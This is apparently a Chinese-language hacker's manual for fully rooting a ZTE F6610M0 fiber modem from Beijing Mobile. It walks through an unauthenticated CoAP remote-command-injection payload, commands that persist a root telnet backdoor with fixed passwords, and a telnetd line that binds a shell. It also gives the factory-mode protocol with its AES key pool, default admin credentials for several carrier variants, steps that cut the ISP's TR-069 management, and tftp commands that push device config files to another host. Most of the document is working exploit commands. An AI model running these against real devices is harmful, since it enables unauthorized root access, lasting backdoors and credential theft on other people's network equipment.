# 中兴 ZXHN F6610M0（北京移动）完全夺权手册

从运营商哑管道到完整 root 的所有路径、协议细节、实测命令与踩坑记录。
实机验证：2026-12-23，固件 V2.2.0P1T11，SN F00C51-ZTEGDE****（ZTE OUI F00C51）。

主要参考：恩山帖《中兴Telnet无超密模式的实现》
<https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8491452>
（G1615 httpd 工厂模式逆向，本手册 §4.2 三路校验的出处）。

---

## 0. 终态速查

| 通道 | 地址 | 凭据 | 备注 |
|---|---|---|---|
| telnet | 192.168.1.1:23 | root / Zte521 | uid=0，重启自启已实测 |
| Web 超管 | http://192.168.1.1 | CMCCAdmin / aDm8H%MdA | Level 1 全菜单 |
| Web 普通 | 同上 | webtest / webtest123 | AU2 改写，Level 2 备用 |
| CoAP RCE | UDP 5683 | 无 | 未授权 root 级，最强保命 |
| SMB | \\192.168.1.1 | guest | Users/Share2 可进，SHARE(配置区) ACL 拒 |

TR-069 已断根（Tr069Enable=0），北京移动 RMS 永久失联。

---

## 1. 设备内部构造

- SoC：中兴 ZX279131（ARM Cortex-A53，32 位用户空间 armv7l），Linux 4.19.136
- busybox **1.17.2**，applet 极度精简：
  - **有**：hexdump、tail、grep、sed、awk、find、tftp、wget、gzip、setmac、sendcmd
  - **没有**：dd、base64、od、head、strings、tcpdump、ipcs
- 关键进程：`httpd`（/kmodule/bin/httpd，web+webFac）、`cspd`（root，配置 DB 守护）、
  `tr069d`、`telnetd`、`pc`（程序管理器，rcS 末尾 `pc&` 拉起，托管 telnetd 等）
- 配置 DB：cspd 共享内存为真身，`/userconfig/cfg/db_user_cfg.xml` 为落盘密文
  （ZTE 私有加密，35272 字节，nXkzj3E4cd1artzH 全模式试不出，非必需）
- `/proc/*/mem` 全系统 EIO 读不了（定制内核坑），内存取证死路，别碰
- 自身 MAC 前缀 f0:0c:51（ZTE OUI），WAN 口 f0:0c:51:xx:xx:xx / :xx

---

## 2. 路线 A：CoAP 未授权 RCE（主线，从零到 root）

来源：Viper-Boss/zte-f7610m0-coap-rce-research（F7610M 同门实锤，F6610M0 直接可打）：
<https://github.com/Viper-Boss/zte-f7610m0-coap-rce-research>
OSGi/Java 层 AndLink bundle，Eclipse Californium 2.0.0-M3，监听 UDP 5683，零鉴权。

### 2.1 注入点

```
POST coap://192.168.1.1:5683/qlink/wlantest
Payload: {"LinuxOrder":"<任意shell命令>"}
→ Runtime.exec(new String[]{"/bin/sh","-c",LinuxOrder})
→ 身份 uid=58327(osgi) gid=0(root)
```

分号、管道、重定向全生效。PATH 无 /usr/bin，命令用绝对路径。

### 2.2 提权原理

osgi 用户可调用 `/bin/sendcmd`，真正写库的是 root 的 cspd——借刀写持久化配置。

### 2.3 实操（本仓库 scripts/ 脚本）

```bash
set ONT_HOST=192.168.1.1
python scripts/inject.py id                                # 验证注入
python scripts/inject.py /bin/busybox ps w                 # 进程
python scripts/inject.py /bin/sendcmd 1 DB p TelnetCfg     # 读配置表
```

长输出（CoAP 单包 ~512B 上限）：

```bash
python scripts/inject.py /bin/sendcmd 1 DB p WANC "> /tmp/w 2>&1"
python scripts/inject.py /bin/busybox tail -c +1 /tmp/w    # 分段拉，tail -c +N 跳偏移
```

注意：sendcmd 接管道会失败，必须 `> /tmp/x 2>&1` 重定向。

### 2.4 其他 CoAP 资源

- `/qlink/queryGwExt`：未鉴权泄露 SN/MAC/固件版本
- `.well-known/core`：资源列表
- 5683 若只绑 IPv6（同门设备出现过）：`ip -6 neigh` 找 fe80 链路本地地址直打

---

## 3. telnet 固化（已实测重启自启）

```bash
/bin/sendcmd 1 DB set TelnetCfg 0 Lan_Enable 1
/bin/sendcmd 1 DB set TelnetCfg 0 TSLan_UName root
/bin/sendcmd 1 DB set TelnetCfg 0 TSLan_UPwd Zte521
/bin/sendcmd 1 DB set TelnetCfg 0 TS_UName root
/bin/sendcmd 1 DB set TelnetCfg 0 TS_UPwd Zte521
/bin/sendcmd 1 DB set TelnetCfg 0 Max_Con_Num 99
/bin/sendcmd 1 DB set TelnetCfg 0 ExitTime 999999
/bin/sendcmd 1 DB set TelnetCfg 0 InitSecLvl 3
/bin/sendcmd 1 DB save
```

- telnetd 由 `pc` 按 TelnetCfg 托管，开机自启（重启实测通过）
- 手动拉起兜底：`nohup /bin/telnetd -p 23 -l /bin/sh >/dev/null 2>&1 &`
- 杀旧进程让 pc 重生：`/bin/sendcmd -pc kill <pid>`
- ExitTime 默认 5（秒级踢人），必须改 999999

---

## 4. Web 账号体系与超密真相

### 4.1 DevAuthInfo（sendcmd 直读直写）

| 行 | ViewName | 角色 | 当前值 |
|---|---|---|---|
| 0 | IGD.AU1 | Web 超管 Level 1 | CMCCAdmin / aDm8H%MdA |
| 1 | IGD.AU2 | Web 普通 Level 2 | webtest / webtest123 |
| 2-5 | AU3-AU6 | 禁用 | - |

```bash
/bin/sendcmd 1 DB set DevAuthInfo 0 User CMCCAdmin
/bin/sendcmd 1 DB set DevAuthInfo 0 Pass aDm8H%MdA
/bin/sendcmd 1 DB save
```

- sendcmd 显示层对 User/Pass 永远打 `******` 掩码，但 set 真实生效
- **Web 登录密码源就是这张表**（AU2=webtest 实测登录成功证实）
- 所谓"TR-069 随机化超密"是误诊：AU1 存储密码一直是 aDm8H%MdA，
  之前登不进去是脚本 bug + IP 锁（见 §4.3）

### 4.2 工厂模式三路校验（恩山帖 G1615 逆向，本机同构）

原帖：<https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8491452>
（《中兴Telnet无超密模式的实现》，含 sub_3487C 反汇编全文）

httpd 登录处理（sub_3487C）三路放行：
1. IGD.AU1（超密）→ 开
2. IGD.AU2（普通用户）→ 开
3. TagParam 2185(rreset)=1 时：用户名 `factorymode`，密码 = `/etc/hardcodefile/webpri`
   解密后 `WebRepKey` 字段（每机独立！本机 ≠ 帖子的 nE%jA@5b，webpri 184 字节
   已拉回，CspHardCodeParamGet 私有加密未解出）

2185 置位：`/bin/setmac 1 2185 1`（busybox 自带 setmac，实测 success）。
TR-069 下发会打回 0——本机已断 TR-069，永久有效。

### 4.3 Web 登录协议（脚本版，已修通）

```
GET /  →  提取两个值（都是服务器每次渲染动态给的！）：
         Frm_Loginchecktoken = "xxxxxxxx"   （页面内嵌 JS 赋值）
         Frm_Logintoken      = "8"          （递增计数器，写死 1 必死！）

POST /   Cookie: _TESTCOOKIEHTTP=1   （GET 时 Set-Cookie 带上）
         Content-Type: application/x-www-form-urlencoded
         Body(gb2312):
         Frm_Logintoken=<动态值>
         &Frm_Loginchecktoken=<token>
         &Right=
         &Username=<用户名>
         &UserRandomNum=<8位随机数 10000000-99999999>
         &Password=sha256hex(明文密码+UserRandomNum)   ← 小写hex，密码在前随机数在后
         &action=login

成功 = 32606 字节管理页（start.ghtml 内容）
失败 = 8346~8357 字节登录页弹回，errnote 空，静默
```

**坑**：连续 3 次失败触发 IP 锁（~60 秒级，页面显示倒计时），连打脚本必撞。

---

## 5. webFac 工厂协议（80 端口，完整规格）

8080 是 Jetty 风格黑洞（任意路径 GET 回 `no_cmd_match`，POST 回空 200），**webFac 在 80**。
协议移植自 Hut-hzf/ung220z-tool（ontkit/zte_factory.py）与 Septrum101/zteOnu：
<https://github.com/Hut-hzf/ung220z-tool> 、<https://github.com/Septrum101/zteOnu>

### 5.1 握手流程

```
1. GET  /                              # 激活 web 服务
2. POST /webFac  body=SendSq.gch       # 复位；400 或空200 = 就绪
3. POST /webFac  body=RequestFactoryMode.gch   # 设备主动断连属正常
4. POST /webFac  body=SendSq.gch?rand=N\r\n    # N=任意(用当前秒)
   响应决定协议版本：
   - 空          → v1（老固件）
   - newrand=X   → v2（本机，2022 系）
   - re_rand=X&M&<mac> → v3（2024-2026，泄露设备MAC）
   - mipsrand=X  → M（MIPS 分支）
5. POST /webFacEntry  body=AES_ECB(SendInfo.gch?info=12|<46字节MAC魔数>)
6. POST /webFacEntry  body=AES_ECB(CheckLoginAuth.gch?&version50&user=U&pass=P)
7. POST /webFacEntry  body=AES_ECB(FactoryMode.gch?mode=2&user=notused)
   → G7615 等回 FactoryModeAuth.gch?user=<telnet用户>&pass=<telnet密码>
   → 本机回空（此固件 FactoryMode 是死路，凭据走 DevAuthInfo 更直接）
```

### 5.2 v2 密钥派生

```
idx = ((0x1000193 * rand) & 0x3F ^ newrand) % 60
key = AES_KEY_POOL_NEW[idx : idx+24] 每字节 ^0xA5
```

AES_KEY_POOL_NEW（96 字节）：

```
8C 23 65 D1 FC 32 45 37 11 28 71 63 07 20 69 14
73 E7 D4 53 13 24 36 C2 B5 E1 FC CF 8A 9A 41 89
3C 49 CF 5C 72 8C 9E EB 75 0D 3F D1 FE CC 57 65
7A 35 21 3E 68 53 7E 97 02 48 74 71 95 34 53 84
B4 C3 E2 D6 27 3D E6 5D 72 9C BC 3D 03 FD 76 C1
9C 25 A8 92 47 E4 18 0F 24 3F 4F 67 EC 97 F4 99
```

（v1 用 AES_KEY_POOL、v3 用 AES_KEY_POOL_RERAND、M 用 AesKeyPoolM，
完整三池见 scripts/webfac.py）

### 5.3 MAC 魔数（SendInfo，v2 必须）

客户端 MAC（设备看到的 HTTP 请求源 MAC，即你网卡的）编码成 46 字节：

```
12 个小端 uint16：前 6 个 = MAC 每字节在 (w^1271 mod 2537)&0xff 下的原像 v，
后 6 个 = 0 填充。每值打包为 2 数据字节 + 2 零字节（最后值无尾部零）。
设备端校验：对每值算 w^1271 mod 2537 取低字节，前 6 字节须等于 MAC。
payload = b"SendInfo.gch?info=12|" + 46字节
```

历史上设备也认 00:07:29:55:35:57。MAC 不对 SendInfo 仍回 200，但后续门会冷处理。

### 5.4 认证门对照（本机实测）

| 门 | 行为 |
|---|---|
| version50 | 真校验：telecomadmin/nE7jA%5m → 401；zzzz/yyyy → 401；CMCCAdmin/aDm8H%MdA、user/Zk2523Gb、root/Zte521、factorymode/nE%jA@5b → 200 |
| version61 | 全放行 200（含垃圾），无门价值 |

### 5.5 加密容器

AES-128-ECB，零填充（明文恰好 16 倍数时也补满一整块——固件侧多分配 1 字节保 NUL）。
完整可跑实现：scripts/webfac.py、scripts/webfac2.py。

---

## 6. TR-069 断根（已执行）

```bash
/bin/sendcmd 1 DB set MgtServer 0 Tr069Enable 0
/bin/sendcmd 1 DB save
/bin/busybox kill <tr069d_pid>     # 立即生效；不杀则重启后生效
```

- 原 ACS：http://rms.bjyd.chinamobile.com:9092/PATH（北京移动 RMS），
  周期 Inform 12h + ConnectionRequest 反向通道（58000）
- 断后失去：远程改 WiFi（移动爱家）、固件 OTA、超密再随机化、telnet 被关、2185 被打回
- WAN 表三条连接各自独立，断 TR-069 零影响：
  - INTERNET：PPPoE，VLAN 10
  - IPTV：专属桥接，VLAN 1010（MC VLAN 4000）
  - TR069：VLAN 4003（独享，死了不心疼）
- 重启实测：Tr069Enable=0 保持，tr069d idle 零外连，PPPoE/IPTV 正常

---

## 7. 文件外拉三件套

busybox 无 dd/base64，外拉设备文件：

**法一：hexdump + tail（万能）**
```bash
# 设备上
/bin/busybox hexdump -v -e '/1 "%02x"' /userconfig/cfg/db_user_cfg.xml > /tmp/db.hex
/bin/busybox wc -c /tmp/db.hex          # 应为文件字节数×2
# PC 上（scripts/pull_hex.py 自动）
tail -c +1 /tmp/db.hex 经 telnet 拉回 → 去非hex字符 → bytes.fromhex
```

**法二：tftp 直推（最快）**
```bash
# PC 起接收端（scripts/tftpd.py，ACK 必须 4 字节 = opcode+block，多 2 字节 busybox 就卡死）
python scripts/tftpd.py out.bin
# 设备上
/bin/busybox tftp -p -l /userconfig/cfg/db_user_cfg.xml -r db.xml 192.168.1.9
```

**法三：CoAP 分段读**（见 §2.3，适合小文件/实时输出）

已拉回物料：db_user_cfg.bin（35272B 密文）、webpri.bin（184B 密文）、
httpd maps、全 DB 表清单。

---

## 8. sendcmd CheatSheet

```
sendcmd 1 DB p <表>              # 读表（密码字段掩码 ******）
sendcmd 1 DB pti <表>            # 表结构/字段模式
sendcmd 1 DB set <表> <行> <字段> <值>
sendcmd 1 DB save                # 落盘 db_user_cfg.xml
sendcmd 1 DB all                 # 全部表名+ID（388 张）
sendcmd 1 DB fc /tmp/x.bin       # 压缩导出用户配置
sendcmd 1 DB fuc /tmp/x.bin      # 导入恢复
sendcmd 1 DB debug 1             # 关键参数免重启可见
sendcmd -pc kill <pid>           # 程序管理器杀进程（自动重生）
sendcmd -pc show                 # 所有托管程序
```

常用表：TelnetCfg、DevAuthInfo、MgtServer、WANC、WLANPSK（WiFi密码）、
SambaUser、TR069ClearPwd（TR-069 可清空的密码清单）。

---

## 9. 复活链路（按优先级）

1. **CoAP RCE**（UDP 5683）：本地未授权，OSGi bundle 自愈（删了自动重建），
   ACS 远程打不掉。一切挂了都从这复活。
2. **telnet root/Zte521**：LAN 内永远在（除非手工恢复出厂）。
3. **Web CMCCAdmin**：会话级，随 TR-069 已断无威胁。
4. 恢复出厂兜底：CoAP 注入 `/bin/sendcmd 1 DB lplreset`（长按复位等效）
   或物理 reset，重启后 CoAP 通道秒回。

---

## 10. 作战时间线（2026-12-22/23）

1. 恩山帖《中兴Telnet无超密模式的实现》（tid=8491452）给出工厂模式三路校验
   + factorymode/WebRepKey 机制
2. webFac 80 端口打穿：v2 握手（newrand）、MAC 魔数 SendInfo、version50 真门
   ——FactoryMode.gch 本机回空，此固件不走吐凭据路线
3. 发现同门研究仓库：F7610M CoAP RCE → UDP 5683 注入一发入魂，osgi/gid=root
4. sendcmd 固化 TelnetCfg + DevAuthInfo（AU1=CMCCAdmin/aDm8H%MdA，AU2=webtest/webtest123）
5. 字节级代理取证揪出 web 登录弹回真凶：Frm_Logintoken 动态值被写死成 1 + IP 锁
6. 浏览器/脚本双验证超管登录，32606 字节管理页
7. MgtServer Tr069Enable=0 断根，真实重启验证：telnet 自启 ✓ TR-069 死 ✓ 上网/IPTV 正常 ✓

---

## 11. 脚本清单（scripts/）

| 脚本 | 用途 |
|---|---|
| inject.py | CoAP RCE 注入 + 分段读文件 |
| coapcli.py | CoAP 底层客户端（ONT_HOST 环境变量，源自 Viper-Boss 仓库） |
| tel.py | telnet root/Zte521 客户端，argv 即命令 |
| factorylogin.py | Web 登录（已修 logintoken），用法：`python factorylogin.py <user> <pass> <out.html> [host]` |
| webfac.py / webfac2.py | webFac v2 完整实现（三密钥池/魔数/门对照/暴力矩阵） |
| pull_hex.py / pull_file.py / tftpd.py | 设备文件外拉三件套 |
| proxy_log.py | 字节级 HTTP 代理取证 |
| dec.py | db_user_cfg/webpri 解密轮询（未破） |

依赖：Python 3.8+，`cryptography`（webfac 用），其余纯标准库。

---

## 12. 适用面与变体

- **同 SoC 变体**（ZX279131 系）：F6610M0/F7610M/G1615/G7615 等移动/联通/电信定制，
  CoAP qlink/wlantest 注入通用（AndLink 是移动系标配）
- **webFac 协议版本**按 SendSq 响应选池：空=v1、newrand=v2、re_rand=v3、mipsrand=M
- **FactoryMode.gch 回空**是部分移动固件特性，凭据直接从 DevAuthInfo 拿更稳
- 联通版 regioncode=307（北京）无管理员密码概念，AU2 即超用（恩山帖）
- 电信版 telecomadmin/nE7jA%5m 默认超密照旧

---

## 13. 参考链接

恩山无线论坛（right.com.cn）：

- 中兴Telnet无超密模式的实现（主参考，G1615 httpd 逆向 + sub_3487C 全反汇编）：
  <https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8491452>
- 前几天某鱼花钱开中兴TELNET老板留下了个软件（卖家工具生态样本）：
  <https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8480075>
- 遇到棘手问题，移动f6610m0光猫：
  <https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8428915>
- 中兴F6610M0开telnet死活有问题，求大佬解惑：
  <https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8449019>
- 移动 ZXHN F6610M0 光猫怎么获取超级密码？：
  <https://www.right.com.cn/forum/thread-8391405-1-1.html>
- 广东移动ZXHN F6610M0，怎么获取超级密码：
  <https://www.right.com.cn/forum/thread-8401734-1-1.html>

GitHub：

- Viper-Boss/zte-f7610m0-coap-rce-research（F7610M CoAP RCE 全链 + 固件架构）：
  <https://github.com/Viper-Boss/zte-f7610m0-coap-rce-research>
- Hut-hzf/ung220z-tool（多厂商光猫工具包，中兴 webFac 协议移植）：
  <https://github.com/Hut-hzf/ung220z-tool>
- Septrum101/zteOnu（webFac v1/v2/v3/M 四分支 Go 实现，协议规格最完整）：
  <https://github.com/Septrum101/zteOnu>
